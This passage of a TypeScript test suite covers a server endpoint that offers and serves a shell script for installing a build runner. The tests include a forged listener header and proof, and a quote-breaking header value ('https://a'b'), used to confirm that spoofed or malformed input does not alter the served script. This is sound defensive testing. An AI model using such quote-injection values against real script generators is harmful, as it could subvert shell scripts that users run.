        command: pinned,
      });
      expect(get).not.toHaveBeenCalled();
    }
  });

  it("copies the web origin one-liner when the runner listener is disabled", async () => {
    const { response } = await serve(
      {
        endpoint: () =>
          Promise.reject(
            new RunnerRequestError(409, "Runner enrollment is disabled.")
          ),
      },
      installer
    );
    expect(response.json().command).toBe(
      runnerInstallCommand({ origin: webOrigin })
    );
  });

  it("offers no command when this build serves no runner artifacts", async () => {
    for (const options of [{ enabled: false }, { revision: null }]) {
      const { response } = await serve(options, installer);
      expect(response.json().command).toBeNull();
    }
  });

  it("suppresses the command while artifact preparation failures are cached", async () => {
    const { response, get, artifactEndpoint } = await serve(
      { preparationFailed: true },
      installer
    );
    expect(response.json().command).toBeNull();
    expect(get).not.toHaveBeenCalled();
    expect(artifactEndpoint).not.toHaveBeenCalled();
  });

  const tooOld: RunnerDownloadProblem = {
    reason: "gh_too_old",
    ghVersion: "2.45.0",
    minimum: "2.57.0",
  };

  it("names the controller's gh problem instead of offering a command", async () => {
    const { response, get, artifactEndpoint } = await serve(
      { blocked: tooOld },
      installer
    );
    expect(response.json()).toEqual({
      revision,
      version,
      source: null,
      command: null,
      blocked: {
        reason: "gh_too_old",
        ghVersion: "2.45.0",
        minimum: "2.57.0",
      },
    });
    expect(get).not.toHaveBeenCalled();
    expect(artifactEndpoint).not.toHaveBeenCalled();
  });

  it("serves a script that prints the controller's gh problem", async () => {
    for (const request of [script, relayed]) {
      const { response } = await serve({ blocked: tooOld }, request);
      const result = await pipe(response.body);
      expect(result.code).toBe(1);
      expect(result.stderr).toBe(
        "error: GitHub CLI 2.45.0 on the Dispatch machine is too old to verify runner downloads. Update it to 2.57.0 or newer.\n"
      );
    }
    const missing = await serve(
      {
        blocked: { reason: "gh_missing", ghVersion: null, minimum: "2.57.0" },
      },
      script
    );
    expect((await pipe(missing.response.body)).stderr).toContain(
      "has no GitHub CLI to verify runner downloads"
    );
    // A failed verification is reported as such, not as a gh problem.
    const failed = await serve(
      { blocked: { reason: "verification_failed" } },
      installer
    );
    expect(failed.response.json()).toMatchObject({
      command: null,
      blocked: { reason: "verification_failed" },
    });
    const failedScript = await serve(
      { blocked: { reason: "verification_failed" } },
      script
    );
    const result = await pipe(failedScript.response.body);
    expect(result.stderr).toContain("could not fetch and verify");
    expect(result.stderr).not.toContain("GitHub CLI");
  });

  it("ignores an inbound listener marker and forged proof on the web origin", async () => {
    const ordinary = await serve({}, script);
    for (const headers of [
      { "x-dispatch-runner-listener": listenerOrigin },
      {
        "x-dispatch-runner-listener": listenerOrigin,
        "x-dispatch-runner-listener-proof": "forged",
      },
    ]) {
      const marked = await serve({}, { ...script, headers });
      expect(marked.response.body).toBe(ordinary.response.body);
      expect(marked.response.body).not.toContain(caPem.split("\n")[1]);
    }
  });

  it("serves the listener script with its CA, and the web script without", async () => {
    const viaListener = await serve({}, relayed);
    expect(viaListener.response.statusCode).toBe(200);
    expect(viaListener.response.headers["content-type"]).toMatch(
      /^text\/x-shellscript/
    );
    expect(viaListener.response.body).toBe(runnerInstallScript(release));
    // Serving a script never prepares or re-keys the listener.
    expect(viaListener.artifactEndpoint).not.toHaveBeenCalled();

    const viaWeb = await serve({}, script);
    expect(viaWeb.response.body).toBe(
      runnerInstallScript({
        origin: webOrigin,
        revision,
        version,
        command: runnerInstallCommand({ origin: webOrigin }),
      })
    );
  });

  it("embeds the dev build's digests in the served script", async () => {
    const { response } = await serve({ kind: "dev" }, relayed);
    expect(response.body).toBe(runnerInstallScript({ ...release, dev }));
  });

  it("serves a script that fails when no installer can be offered", async () => {
    for (const [options, request] of [
      [{ enabled: false }, script],
      [{ listener: undefined }, relayed],
    ] as const) {
      const { response } = await serve(options, request);
      const result = await pipe(response.body);
      expect(result.code).toBe(1);
      expect(result.stderr).toMatch(/^error: /);
    }
    const bad = await serve(
      {},
      { ...script, headers: { "x-dispatch-runner-listener": "https://a'b" } }
    );
    expect(bad.response.statusCode).toBe(200);
    const ordinary = await serve({}, script);
    expect(bad.response.body).toBe(ordinary.response.body);
    expect(bad.response.body).not.toContain(caPem.split("\n")[1]);
  });
});
